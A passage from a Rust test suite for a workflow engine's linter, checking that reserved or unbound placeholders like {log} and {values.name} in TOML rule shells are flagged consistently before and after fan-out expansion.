            suggestion.contains("did you mean `{config.outdir}`"),
            "a matching [config] key must produce the config-prefix hint: {suggestion}"
        );
    }

    #[test]
    fn w024_shell_surface_keeps_the_literal_execution_wording() {
        // A shell-only token (like `{outdir}` with no engine meaning) really
        // does reach the shell literally — the original warning stays.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "probe"
            shell = "echo {outdir}/probe.txt > probe.txt"
            output = ["probe.txt"]
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let diagnostics = lint_format(&config, None);
        let hit = diagnostics
            .iter()
            .find(|d| d.code == "W024" && d.message.contains("outdir"))
            .expect("W024 for {outdir}");
        assert!(
            hit.message.contains("stay literal at run time"),
            "shell-surface wording must stay truthful: {}",
            hit.message
        );
        assert!(
            !hit.suggestion
                .as_deref()
                .unwrap_or_default()
                .contains("did you mean"),
            "no config key exists, so no config hint may fire"
        );
    }

    #[test]
    fn validate_flags_reserved_placeholders_without_a_declaration() {
        // Issue #1463 F1: `{log}`/`{memory}`/`{chunks}` are engine-reserved
        // and only a rule declaration binds them. The three static gates
        // (validate/lint/dry-run) must catch the authoring error instead of
        // exiting 0 while `run` fails.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "probe"
            shell = "echo hi 2> {log} && echo mem={memory} # {chunks}"
            output = ["probe.txt"]
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        let e024: Vec<&Diagnostic> = result
            .diagnostics
            .iter()
            .filter(|d| d.code == "E024")
            .collect();
        let messages = e024
            .iter()
            .map(|d| d.message.as_str())
            .collect::<Vec<_>>()
            .join("\n");
        assert!(messages.contains("{log}"), "{messages}");
        assert!(messages.contains("{memory}"), "{messages}");
        assert!(
            !messages.contains("{chunks}"),
            "a shell comment is prose, not executed code: {messages}"
        );
        // The hint names the real declaration, never the fan-out sources.
        assert!(
            e024.iter().any(|d| d
                .suggestion
                .as_deref()
                .is_some_and(|s| s.contains("`log =") && !s.contains("sample_pattern"))),
            "{e024:?}"
        );
    }

    #[test]
    fn declared_reserved_placeholders_do_not_trip_e024() {
        // The declared forms are legitimate: `{log}` with `log =`,
        // `{memory}` with memory, `{chunks}` inside a transform combine
        // stage, and `[defaults] memory` supplying the memory binding.
        let toml = r#"
            [workflow]
            name = "test"

            [defaults]
            memory = "4G"

            [[rules]]
            name = "declared"
            shell = "echo hi 2> {log} && echo mem={memory} > out.txt"
            log = "logs/declared.log"
            output = ["out.txt"]

            [[rules]]
            name = "merge"
            output = ["merged.txt"]
            transform = { split = { by = "part", values = ["a", "b"] }, map = "echo {input} > {output}", combine = { shell = "cat {chunks} > {output}" } }
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(
            result.diagnostics.iter().all(|d| d.code != "E024"),
            "{:?}",
            result.diagnostics
        );
    }

    #[test]
    fn reserved_placeholder_findings_name_rule_and_fix() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "probe"
            shell = "echo hi 2> {log}"
            output = ["probe.txt"]
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let findings = reserved_placeholder_findings(&config);
        assert_eq!(findings.len(), 1, "{findings:?}");
        assert!(findings[0].contains("rule 'probe'"), "{findings:?}");
        assert!(findings[0].contains("`log ="), "{findings:?}");
    }

    /// Issue #1463 review F1: inputs and `when` conditions are NOT scanned
    /// statically — a reserved token there only reaches the execution gate
    /// when a command interpolates it, so E024 must not claim a runtime
    /// failure that does not happen.
    #[test]
    fn e024_ignores_reserved_tokens_confined_to_inputs_and_when() {
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "probe"
            input = ["{log}.txt"]
            output = ["probe.txt"]
            when = "config.mode == 'x'"
            shell = "echo hi > probe.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(
            result.diagnostics.iter().all(|d| d.code != "E024"),
            "an input/when-only reserved token is not a runtime failure: {:?}",
            result.diagnostics
        );
    }

    /// Issue #1463 delta review item 1: once a rendered command interpolates
    /// the input, the pattern's reserved token survives into the gated
    /// command — the static gates must flag it (validate/lint/dry-run used
    /// to stay green while run failed). The index/named forms are matched
    /// precisely so an unused input is not falsely flagged.
    #[test]
    fn e024_flags_reserved_tokens_in_an_interpolated_input() {
        // Bare `{input}` interpolates every pattern.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "probe"
            input = ["{log}.txt"]
            output = ["probe.txt"]
            shell = "cat {input} > probe.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        let hit = result
            .diagnostics
            .iter()
            .find(|d| d.code == "E024")
            .expect("an interpolated input must be flagged");
        assert!(hit.message.contains("input path"), "{hit:?}");
        assert!(
            hit.suggestion
                .as_deref()
                .unwrap_or_default()
                .contains("input paths"),
            "{hit:?}"
        );

        // `{input[1]}` interpolates only input #1; input #0 with the token
        // stays unused and must not be flagged.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "probe"
            input = ["{log}.txt", "ok.txt"]
            output = ["probe.txt"]
            shell = "cat {input[1]} > probe.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(
            result.diagnostics.iter().all(|d| d.code != "E024"),
            "an un-interpolated input is not a runtime failure: {:?}",
            result.diagnostics
        );

        // A transform rule's generated map rules keep the AUTHORED input
        // (`map_rule.input = map_input` in `config/expand.rs`), so a map
        // shell's `{input}` interpolates it — the static gates must flag
        // exactly what the plan gate flags on the generated map rule
        // (issue #1463 second delta review item 1).
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "merge"
            input = ["{log}.txt"]
            output = ["merged.txt"]
            transform = { split = { by = "part", values = ["a", "b"] }, map = "cat {input} > {output}" }
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        let hit = result
            .diagnostics
            .iter()
            .find(|d| d.code == "E024")
            .expect("a transform map shell's {input} interpolates the authored input");
        assert!(hit.message.contains("input path"), "{hit:?}");

        // A map shell that never names `{input}` leaves the authored
        // pattern unused — no finding.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "merge"
            input = ["{log}.txt"]
            output = ["merged.txt"]
            transform = { split = { by = "part", values = ["a", "b"] }, map = "echo {part} > {output}" }
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(
            result.diagnostics.iter().all(|d| d.code != "E024"),
            "an input no map command interpolates is not a runtime failure: {:?}",
            result.diagnostics
        );

        // The combine shell's `{input}` is the generated chunk-output
        // list, not the authored pattern — a combine-only `{input}` does
        // not reach the authored token.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "merge"
            input = ["{log}.txt"]
            output = ["merged.txt"]
            transform = { split = { by = "part", values = ["a", "b"] }, map = "echo {part} > {output}", combine = { shell = "cat {input} > merged.txt" } }
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(
            result.diagnostics.iter().all(|d| d.code != "E024"),
            "the combine shell input is the chunk list, not the authored pattern: {:?}",
            result.diagnostics
        );
    }

    /// Issue #1463 delta review item 2: a fan-out-bound wildcard named like a
    /// reserved token is substituted at expansion — validate/lint must not
    /// fail E024 while run succeeds. A workflow with NO such source still
    /// reports the true unbound `{log}`.
    #[test]
    fn e024_ignores_fanout_bound_reserved_names_but_flags_a_true_unbound_one() {
        let toml = r#"
            [workflow]
            name = "test"

            [[sample_groups]]
            name = "cohort"
            samples = ["S1"]
            metadata = { log = "sample-log" }

            [[rules]]
            name = "meta_bound"
            output = ["meta_{sample}.txt"]
            shell = "echo {log} > {output}"

            [[rules]]
            name = "scatter_bound"
            output = ["scatter_{log}.txt"]
            shell = "echo {log} > {output}"
            scatter = { variable = "log", values = ["a", "b"] }
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(
            result.diagnostics.iter().all(|d| d.code != "E024"),
            "a metadata-column/scatter-bound {{log}} is not an error: {:?}",
            result.diagnostics
        );

        // No fan-out source anywhere: the same token is a true defect.
        let toml = r#"
            [workflow]
            name = "test"

            [[rules]]
            name = "plain"
            output = ["plain.txt"]
            shell = "echo {log} > plain.txt"
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        let e024: Vec<&Diagnostic> = result
            .diagnostics
            .iter()
            .filter(|d| d.code == "E024")
            .collect();
        assert_eq!(e024.len(), 1, "{:?}", result.diagnostics);
        assert_eq!(e024[0].rule.as_deref(), Some("plain"));
    }

    /// Issue #1463 delta reviews: the plan gate scans the EXPANDED
    /// workflow, where `scatter` and the fan-out triggers are cleared and
    /// instances are renamed. A bound `{log}` in `envvars`/a referenced
    /// parameter is substituted per instance at execution, so the plan
    /// gate must not fail after expansion — the recorded per-instance
    /// bindings (`instance_bindings`: scatter, `[[values]]`, and the
    /// `[[sample_groups]]`/`[[pairs]]` combo including metadata columns)
    /// carry the model.
    ///
    /// Each source is pinned in its OWN workflow so a fixture cannot be
    /// satisfied through an incidental fan-out over another source (final
    /// delta review: the earlier combined fixture's "scatter" rules also
    /// fanned out over the pair metadata `log`).
    #[test]
    fn e024_shadow_model_survives_expansion_for_envvars_and_params() {
        let expanded_findings = |toml: &str| {
            let mut config = WorkflowConfig::parse(toml).unwrap();
            config.expand_wildcards().unwrap();
            reserved_placeholder_findings(&config)
        };

        // 1. Pure scatter, no pairs/groups/values anywhere in the workflow.
        let findings = expanded_findings(
            r#"
            [workflow]
            name = "scatter-only"

            [[rules]]
            name = "env_rule"
            output = ["env_{log}.txt"]
            shell = "echo $EXTRA > env_{log}.txt"
            envvars = { EXTRA = "{log}" }
            scatter = { variable = "log", values = ["a", "b"] }

            [[rules]]
            name = "param_rule"
            output = ["param_{log}.txt"]
            params = { label = "{log}" }
            shell = "echo {params.label} > param_{log}.txt"
            scatter = { variable = "log", values = ["a", "b"] }
        "#,
        );
        assert!(findings.is_empty(), "pure scatter: {findings:?}");

        // 2. Pure [[sample_groups]] metadata, no scatter.
        let findings = expanded_findings(
            r#"
            [workflow]
            name = "group-only"

            [[sample_groups]]
            name = "cohort"
            samples = ["S1"]
            metadata = { log = "sample-log" }

            [[rules]]
            name = "env_rule"
            output = ["group_{sample}.txt"]
            shell = "echo $EXTRA > group_{sample}.txt"
            envvars = { EXTRA = "{log}" }

            [[rules]]
            name = "param_rule"
            output = ["gparam_{sample}.txt"]
            params = { label = "{log}" }
            shell = "echo {params.label} > gparam_{sample}.txt"
        "#,
        );
        assert!(findings.is_empty(), "group metadata: {findings:?}");

        // 3. Pure [[pairs]] metadata, no scatter.
        let findings = expanded_findings(
            r#"
            [workflow]
            name = "pair-only"

            [[pairs]]
            pair_id = "P1"
            experiment = "S1"
            control = "S2"
            metadata = { log = "pair-log" }

            [[rules]]
            name = "env_rule"
            output = ["pair_{pair_id}.txt"]
            shell = "echo $EXTRA > pair_{pair_id}.txt"
            envvars = { EXTRA = "{log}" }

            [[rules]]
            name = "param_rule"
            output = ["pparam_{pair_id}.txt"]
            params = { label = "{log}" }
            shell = "echo {params.label} > pparam_{pair_id}.txt"
        "#,
        );
        assert!(findings.is_empty(), "pair metadata: {findings:?}");

        // 4. [[sample_groups]] metadata × scatter over a DIFFERENT
        //    variable: the pre-scatter combo must survive the scatter
        //    rename, or both the plan gate and the runtime substitution
        //    lose the metadata value (final delta review).
        let toml = r#"
            [workflow]
            name = "group-scatter"

            [[sample_groups]]
            name = "cohort"
            samples = ["S1"]
            metadata = { log = "sample-log" }

            [[rules]]
            name = "env_rule"
            output = ["scenv_{sample}_{chunk}.txt"]
            shell = "echo $EXTRA > scenv_{sample}_{chunk}.txt"
            envvars = { EXTRA = "{log}" }
            scatter = { variable = "chunk", values = ["a", "b"] }

            [[rules]]
            name = "param_rule"
            output = ["scparam_{sample}_{chunk}.txt"]
            params = { label = "{log}" }
            shell = "echo {params.label} > scparam_{sample}_{chunk}.txt"
            scatter = { variable = "chunk", values = ["a", "b"] }
        "#;
        let mut config = WorkflowConfig::parse(toml).unwrap();
        config.expand_wildcards().unwrap();
        let findings = reserved_placeholder_findings(&config);
        assert!(
            findings.is_empty(),
            "group metadata + scatter: {findings:?}"
        );
        // The scattered instance really carries BOTH bindings — the model
        // the executor's substitution floor reads.
        let scattered = config
            .rules
            .iter()
            .find(|rule| rule.name.starts_with("env_rule") && rule.name.ends_with("_a"))
            .expect("the env_rule scatter instance exists");
        let bindings = config.instance_bindings(&scattered.name);
        assert_eq!(
            bindings.get("log").map(String::as_str),
            Some("sample-log"),
            "the metadata binding must survive the scatter rename: {bindings:?}"
        );
        assert_eq!(
            bindings.get("chunk").map(String::as_str),
            Some("a"),
            "the scatter variable stays bound: {bindings:?}"
        );

        // 5. Negative (over-approximation): the metadata column exists
        //    workflow-wide, but the rule never fans out (no trigger uses
        //    it) — `{log}` stays a true defect after expansion.
        let findings = expanded_findings(
            r#"
            [workflow]
            name = "metadata-not-a-source"

            [[sample_groups]]
            name = "cohort"
            samples = ["S1"]
            metadata = { log = "sample-log" }

            [[rules]]
            name = "plain"
            output = ["plain.txt"]
            shell = "echo $EXTRA > plain.txt"
            envvars = { EXTRA = "{log}" }
        "#,
        );
        assert_eq!(findings.len(), 1, "{findings:?}");
        assert!(findings[0].contains("envvars value"), "{findings:?}");
    }

    /// Issue #1470: a transform-generated map/combine instance must carry
    /// the parent fan-out combo. The fan-out pass bakes the authored
    /// rule's own fields but never `transform.map`/`combine.shell`, so a
    /// metadata token such as `{log}` stays literal in the generated
    /// shell; without the carried binding the static/plan gates believed
    /// the token was bound while the executor had no value for it.
    #[test]
    fn e024_transform_map_combine_carry_fanout_bindings() {
        // [[sample_groups]] metadata `log` × transform.
        let toml = r#"
            [workflow]
            name = "group-transform"

            [[sample_groups]]
            name = "cohort"
            samples = ["S1"]
            metadata = { log = "sample-log" }

            [[rules]]
            name = "merge"
            input = ["raw/{sample}.txt"]
            output = ["merged/{sample}.txt"]
            transform = { split = { by = "part", values = ["a"] }, map = "echo {log} > {output}", combine = { shell = "echo {log} > {output}" } }
        "#;
        let mut config = WorkflowConfig::parse(toml).unwrap();
        // validate/lint surface: the authored rule fans out over the group,
        // and the branch model predicts the metadata binding.
        let result = validate_format(&config);
        assert!(
            result.diagnostics.iter().all(|d| d.code != "E024"),
            "the authored rule's fan-out binds {{log}}: {:?}",
            result.diagnostics
        );
        config.expand_wildcards().unwrap();
        // Plan-time surface: the generated instances really carry the
        // metadata value — the model the executor's substitution reads.
        let findings = reserved_placeholder_findings(&config);
        assert!(findings.is_empty(), "group metadata: {findings:?}");
        for generated in ["merge_cohort_S1_a", "merge_cohort_S1_combine"] {
            let rule = config
                .get_rule(generated)
                .unwrap_or_else(|| panic!("{generated} was generated"));
            let bindings = config.instance_bindings(&rule.name);
            assert_eq!(
                bindings.get("log").map(String::as_str),
                Some("sample-log"),
                "{generated} must carry the group metadata binding: {bindings:?}"
            );
            assert_eq!(
                bindings.get("sample").map(String::as_str),
                Some("S1"),
                "{generated} keeps the rest of the parent combo: {bindings:?}"
            );
        }

        // [[pairs]] metadata `log` × transform: the same carry through the
        // pair branch.
        let toml = r#"
            [workflow]
            name = "pair-transform"

            [[pairs]]
            pair_id = "P1"
            experiment = "S1"
            control = "S2"
            metadata = { log = "pair-log" }

            [[rules]]
            name = "merge"
            input = ["raw/{pair_id}.txt"]
            output = ["merged/{pair_id}.txt"]
            transform = { split = { by = "part", values = ["a"] }, map = "echo {log} > {output}" }
        "#;
        let mut config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(
            result.diagnostics.iter().all(|d| d.code != "E024"),
            "the authored pair rule's fan-out binds {{log}}: {:?}",
            result.diagnostics
        );
        config.expand_wildcards().unwrap();
        let findings = reserved_placeholder_findings(&config);
        assert!(findings.is_empty(), "pair metadata: {findings:?}");
        let map = config.get_rule("merge_P1_a").expect("pair map rule");
        let bindings = config.instance_bindings(&map.name);
        assert_eq!(
            bindings.get("log").map(String::as_str),
            Some("pair-log"),
            "the pair metadata binding must reach the map rule: {bindings:?}"
        );

        // [[values]] combo × transform: the values binding is recorded in
        // `expansion_values`, which must survive the generated rename too.
        let toml = r#"
            [workflow]
            name = "values-transform"

            [[values]]
            name = "lane"
            values = ["L1"]

            [[rules]]
            name = "merge"
            input = ["raw/{lane}.txt"]
            output = ["merged/{lane}.txt"]
            transform = { split = { by = "part", values = ["a"] }, map = "echo {lane} > {output}" }
        "#;
        let mut config = WorkflowConfig::parse(toml).unwrap();
        config.expand_wildcards().unwrap();
        let map = config.get_rule("merge_lane_L1_a").expect("values map rule");
        let bindings = config.instance_bindings(&map.name);
        assert_eq!(
            bindings.get("lane").map(String::as_str),
            Some("L1"),
            "the [[values]] binding must reach the map rule: {bindings:?}"
        );

        // Negative (over-approximation): the metadata column exists
        // workflow-wide, but the transform rule never fans out (no trigger
        // text names the group vocabulary), so `{log}` stays a true
        // defect — the static gates AND the plan-time model must reject it.
        let toml = r#"
            [workflow]
            name = "metadata-not-a-source"

            [[sample_groups]]
            name = "cohort"
            samples = ["S1"]
            metadata = { log = "sample-log" }

            [[rules]]
            name = "merge"
            input = ["raw/in.txt"]
            output = ["merged.txt"]
            transform = { split = { by = "part", values = ["a"] }, map = "echo {log} > {output}" }
        "#;
        let config = WorkflowConfig::parse(toml).unwrap();
        let result = validate_format(&config);
        assert!(
            result.diagnostics.iter().any(|d| d.code == "E024"),
            "an unbound {{log}} in a transform map shell is static E024: {:?}",
            result.diagnostics
        );
        let mut config = config;
        config.expand_wildcards().unwrap();
        let findings = reserved_placeholder_findings(&config);
        assert_eq!(
            findings.len(),
            1,
            "the expanded plan gate must agree with validate: {findings:?}"
        );
        assert!(findings[0].contains("rule 'merge_a'"), "{findings:?}");
    }

    /// Issue #1477: `{values.<name>}` is unambiguous engine syntax, so a
    /// name no `[[values]]` table declares can never be bound anywhere.
    /// validate/lint report E024 and the run/dry-run plan gate rejects the
    /// expanded plan (the generated map stage carries the literal token);
    /// a DECLARED table — referenced only from the transform stages — is
    /// bound by the values fan-out and stays green on every gate.
    #[test]
    fn e024_undeclared_values_namespace_fails_every_gate() {
        let undeclared = r#"
            [workflow]
            name = "values-typo"

            [[rules]]
            name = "merge"
            input = ["raw/in.txt"]
            output = ["merged.txt"]
            transform = { split = { by = "part", values = ["a"] }, map = "echo {values.typo} > {output}" }
        "#;
        let mut config = WorkflowConfig::parse(undeclared).unwrap();
        let diagnostics = validate_format(&config).diagnostics;
        let e024: Vec<_> = diagnostics.iter().filter(|d| d.code == "E024").collect();
        assert_eq!(e024.len(), 1, "{diagnostics:?}");
        assert!(e024[0].message.contains("{values.typo}"), "{:?}", e024[0]);
        assert!(
            e024[0]
                .suggestion
                .as_deref()
                .unwrap_or_default()
                .contains("[[values]]"),
            "the hint must name the missing declaration: {:?}",
            e024[0]
        );
        config.expand_wildcards().unwrap();
        let findings = reserved_placeholder_findings(&config);
        assert_eq!(
            findings.len(),
            1,
            "the expanded plan gate must agree with validate: {findings:?}"
        );
        assert!(
            findings[0].contains("rule 'merge_a'") && findings[0].contains("{values.typo}"),
            "{findings:?}"
        );

        // A reserved engine name can never be a `[[values]]` table name, so
        // the hint must not advise declaring one (review of #1477).
        let reserved = WorkflowConfig::parse(
            r#"
            [workflow]
            name = "values-reserved"

            [[rules]]
            name = "merge"
            input = ["raw/in.txt"]
            output = ["merged.txt"]
            shell = "echo {values.log} > merged.txt"
            "#,
        )
        .unwrap();
        let diagnostics = validate_format(&reserved).diagnostics;
        let e024 = diagnostics
            .iter()
            .find(|d| d.code == "E024")
            .expect("a reserved values-namespace name is E024");
        let hint = e024.suggestion.as_deref().unwrap_or_default();
        assert!(hint.contains("reserved name"), "{hint}");
        assert!(
            !hint.contains("[[values]]` table with"),
            "the hint must not advise a declaration the validator rejects: {hint}"
        );

        // Declared table referenced ONLY from the transform stages: the
        // values fan-out binds both spellings, so neither gate reports it.
        for spelling in ["{lane}", "{values.lane}"] {
            let declared = format!(
                r#"
                [workflow]
                name = "values-declared"

                [[values]]
                name = "lane"
                values = ["L1"]

                [[rules]]
                name = "merge"
                input = ["raw/in.txt"]
                output = ["merged.txt"]
                transform = {{ split = {{ by = "part", values = ["a"] }}, map = "echo {spelling} > {{output}}" }}
                "#
            );
            let mut config = WorkflowConfig::parse(&declared).unwrap();
            let diagnostics = validate_format(&config).diagnostics;
            assert!(
                diagnostics.iter().all(|d| d.code != "E024"),
                "declared values table ({spelling}) must not be E024: {diagnostics:?}"
            );
            config.expand_wildcards().unwrap();
            let findings = reserved_placeholder_findings(&config);
            assert!(
                findings.is_empty(),
                "declared values table ({spelling}) must stay green after expansion: {findings:?}"
            );
        }
    }

    /// Issue #1477 review: `{values.<name>}` is the namespaced spelling of
    /// ANY fan-out binding, not only a `[[values]]` table. Pair/group
    /// metadata columns, `sample`/`group`, `input_groups` keys, and
    /// producer-discovered wildcards all bind it, so E024 must stay silent;
    /// only a name no source supplies is a defect. The baked value is
    /// asserted after expansion so the exemption cannot be vacuous.
    #[test]
    fn e024_values_namespace_accepts_non_table_fanout_bindings() {
        let no_e024 = |config: &WorkflowConfig, label: &str| {
            let diagnostics = validate_format(config).diagnostics;
            assert!(
                diagnostics.iter().all(|d| d.code != "E024"),
                "{label}: validate must accept the bound namespace: {diagnostics:?}"
            );
        };

        // (a) pair metadata column.
        let mut pairs = WorkflowConfig::parse(
            r#"
            [workflow]
            name = "values-pair-metadata"

            [[pairs]]
            pair_id = "P1"
            experiment = "S1"
            control = "S2"
            metadata = { lane = "L1" }

            [[rules]]
            name = "merge"
            input = ["raw/{pair_id}.txt"]
            output = ["merged/{pair_id}.txt"]
            shell = "echo {values.lane} > {output}"
            "#,
        )
        .unwrap();
        no_e024(&pairs, "pair metadata");
        pairs.expand_wildcards().unwrap();
        assert!(
            reserved_placeholder_findings(&pairs).is_empty(),
            "pair metadata: the expanded plan gate must agree"
        );
        assert!(
            pairs
                .rules
                .iter()
                .any(|rule| rule.shell.as_deref().is_some_and(|s| s.contains("echo L1"))),
            "the pair metadata value must bake into the instance shell: {:?}",
            pairs
                .rules
                .iter()
                .map(|r| r.shell.as_deref())
                .collect::<Vec<_>>()
        );

        // (b) sample-group metadata column + the `sample` binding itself.
        let mut groups = WorkflowConfig::parse(
            r#"
            [workflow]
            name = "values-group-metadata"

            [[sample_groups]]
            name = "cohort"
            samples = ["S1"]
            metadata = { lane = "L1" }

            [[rules]]
            name = "merge"
            input = ["raw/{sample}.txt"]
            output = ["merged/{sample}.txt"]
            shell = "echo {values.lane}-{values.sample} > {output}"
            "#,
        )
        .unwrap();
        no_e024(&groups, "group metadata + sample");
        groups.expand_wildcards().unwrap();
        assert!(reserved_placeholder_findings(&groups).is_empty());
        assert!(groups.rules.iter().any(|rule| {
            rule.shell
                .as_deref()
                .is_some_and(|s| s.contains("echo L1-S1"))
        }));

        // (c) `input_groups` keys: the domain is discovered at plan time,
        // so an UNEXPANDED rule cannot be judged (W041 returns early for
        // the same reason); the plan gate judges the instances.
        let mut input_groups = WorkflowConfig::parse(
            r#"
            [workflow]
            name = "values-input-groups"

            [[rules]]
            name = "produce"
            output = ["raw/S1.txt"]
            shell = "touch raw/S1.txt"

            [[rules]]
            name = "merge"
            input_groups = [{ pattern = "raw/{sample}.txt", group_by = "sample" }]
            output = ["merged/{sample}.txt"]
            shell = "echo {values.sample} > {output}"
            "#,
        )
        .unwrap();
        no_e024(&input_groups, "input_groups key");
        input_groups.expand_wildcards().unwrap();
        assert!(
            reserved_placeholder_findings(&input_groups).is_empty(),
            "input_groups: the expanded plan gate must agree"
        );
        let instance = input_groups
            .rules
            .iter()
            .find(|rule| rule.name.starts_with("merge_"))
            .expect("the input_groups instance materializes from the producer output");
        assert!(
            instance
                .shell
                .as_deref()
                .is_some_and(|shell| shell.contains("echo S1")),
            "the group key must bake into the instance shell: {:?}",
            instance.shell
        );

        // (d) a pair/group metadata column referenced from an authored
        // transform stage: the fan-out pass bakes the stage text with the
        // same combo, and the static gate must not flag it.
        let mut transform_groups = WorkflowConfig::parse(
            r#"
            [workflow]
            name = "values-transform-metadata"

            [[sample_groups]]
            name = "cohort"
            samples = ["S1"]
            metadata = { lane = "L1" }

            [[rules]]
            name = "merge"
            input = ["raw/{sample}.txt"]
            output = ["merged/{sample}.txt"]
            transform = { split = { by = "part", values = ["a"] }, map = "echo {values.lane} > {output}" }
            "#,
        )
        .unwrap();
        no_e024(&transform_groups, "transform stage metadata");
        transform_groups.expand_wildcards().unwrap();
        assert!(reserved_placeholder_findings(&transform_groups).is_empty());
        assert!(
            transform_groups
                .rules
                .iter()
                .any(|rule| rule.shell.as_deref().is_some_and(|s| s.contains("echo L1"))),
            "the fan-out pass must bake the metadata value into the stage text: {:?}",
            transform_groups
                .rules
                .iter()
                .map(|r| r.shell.as_deref())
                .collect::<Vec<_>>()
        );

        // (e) a producer-discovered `output_pattern` wildcard. The consumer
        // is projected with the producer's wildcard in its combo, so
        // `{values.assembler}` resolves at projection time.
        let pattern = WorkflowConfig::parse(
            r#"
            [workflow]
            name = "values-discovered"

            [[rules]]
            name = "discover"
            output_pattern = "assemblies/{assembler}/contigs.fa"
            shell = "echo discovering"

            [[rules]]
            name = "annotate"
            input = ["placeholder.txt"]
            expand_inputs = [{ pattern = "assemblies/{assembler}/contigs.fa" }]
            output = ["assemblies/{assembler}/annotated.fa"]
            shell = "echo {values.assembler} > {output}"
            "#,
        )
        .unwrap();
        no_e024(&pattern, "discovered wildcard");
    }

    /// Issue #1477 re-review: the scatter pass expands wildcard
    /// placeholders only (`expand_pattern`), never
    /// `expand_values_namespace`, so a scatter variable binds the bare
    /// `{variable}` form but NOT `{values.variable}`. E024 must flag the
    /// namespaced spelling at validate AND on the expanded plan (the
    /// generated scattered instance clears its `scatter` field, so the
    /// variable is recovered from the template chain).
    #[test]
    fn e024_values_namespace_scatter_variable_is_not_a_binding() {
        let namespaced = r#"
            [workflow]
            name = "scatter-values-namespace"

            [[rules]]
            name = "split"
            output = ["chunks/{chunk}.txt"]
            shell = "echo {values.chunk} > {output}"

            [rules.scatter]
            variable = "chunk"
            values = ["a", "b"]
        "#;
        let mut config = WorkflowConfig::parse(namespaced).unwrap();
        let diagnostics = validate_format(&config).diagnostics;
        let e024: Vec<_> = diagnostics.iter().filter(|d| d.code == "E024").collect();
        assert_eq!(e024.len(), 1, "{diagnostics:?}");
        assert!(e024[0].message.contains("{values.chunk}"), "{:?}", e024[0]);
        config.expand_wildcards().unwrap();
        let findings = reserved_placeholder_findings(&config);
        assert_eq!(
            findings.len(),
            2,
            "one per scattered instance: {findings:?}"
        );
        assert!(
            findings
                .iter()
                .all(|finding| finding.contains("{values.chunk}")),
            "{findings:?}"
        );

        // A pre-scatter fan-out renames the rule before the scatter pass,
        // so the expanded instance's template chain is two hops deep — the
        // scatter variable must still be recovered and subtracted.
        let chained = r#"
            [workflow]
            name = "scatter-chain"

            [[sample_groups]]
            name = "cohort"
            samples = ["S1"]

            [[rules]]
            name = "split"
            input = ["raw/{sample}.txt"]
            output = ["chunks/{sample}/{chunk}.txt"]
            shell = "echo {values.chunk} > {output}"

            [rules.scatter]
            variable = "chunk"
            values = ["a"]
        "#;
        let mut config = WorkflowConfig::parse(chained).unwrap();
        assert!(
            validate_format(&config)
                .diagnostics
                .iter()
                .any(|d| d.code == "E024")
        );
        config.expand_wildcards().unwrap();
        let findings = reserved_placeholder_findings(&config);
        assert!(
            !findings.is_empty() && findings.iter().all(|f| f.contains("{values.chunk}")),
            "the chained scattered instance must still be flagged: {findings:?}"
        );

        // The pre-scatter probe must NOT manufacture a meta-implied
        // fan-out: the real rule carries `scatter`, which disables the
        // meta-implied group/pair branch (`rule_fanout_branch` requires
        // `scatter.is_none()`), so the scatter-only name is not supplied.
        let meta_implied = r#"
            [workflow]
            name = "scatter-meta-implied"

            [[sample_groups]]
            name = "cohort"
            samples = ["S1"]
            metadata = { lane = "L1" }

            [[rules]]
            name = "split"
            output = ["{meta.lane}.out"]
            shell = "echo {values.lane} > {output}"

            [rules.scatter]
            variable = "lane"
            values = ["a"]
        "#;
        let mut config = WorkflowConfig::parse(meta_implied).unwrap();
        assert!(
            validate_format(&config)
                .diagnostics
                .iter()
                .any(|d| d.code == "E024"),
            "the metadata column is not supplied by the real (scatter) branch"
        );
        config.expand_wildcards().unwrap();
        let findings = reserved_placeholder_findings(&config);
        assert!(
            !findings.is_empty() && findings.iter().all(|f| f.contains("{values.lane}")),
            "the plan gate must agree with validate: {findings:?}"
        );

        // The bare form is the supported spelling and bakes per instance.
        let bare = r#"
            [workflow]
            name = "scatter-bare-variable"

            [[rules]]
            name = "split"
            output = ["chunks/{chunk}.txt"]
            shell = "echo {chunk} > {output}"

            [rules.scatter]
            variable = "chunk"
            values = ["a", "b"]
        "#;
        let mut config = WorkflowConfig::parse(bare).unwrap();
        assert!(
            validate_format(&config)
                .diagnostics
                .iter()
                .all(|d| d.code != "E024")
        );
        config.expand_wildcards().unwrap();
        assert!(reserved_placeholder_findings(&config).is_empty());
        assert_eq!(
            config.get_rule("split_a").unwrap().shell.as_deref(),
            Some("echo a > {output}")
        );
    }

    /// Issue #1477 final review: `envvars` values, string parameter
    /// values, and the `benchmark` path never receive the values-namespace
    /// expansion, so `{values.<name>}` there is unbound EVEN when a
    /// declared table or a fan-out combo supplies the same name on command
    /// surfaces. validate and the expanded plan gate must agree with the
    /// execution-time gate (which fails the run).
    #[test]
    fn e024_values_namespace_never_binds_non_expanded_surfaces() {
        // Validate E024 count + expanded plan-gate finding count.
        let counts = |toml: &str| -> (usize, usize) {
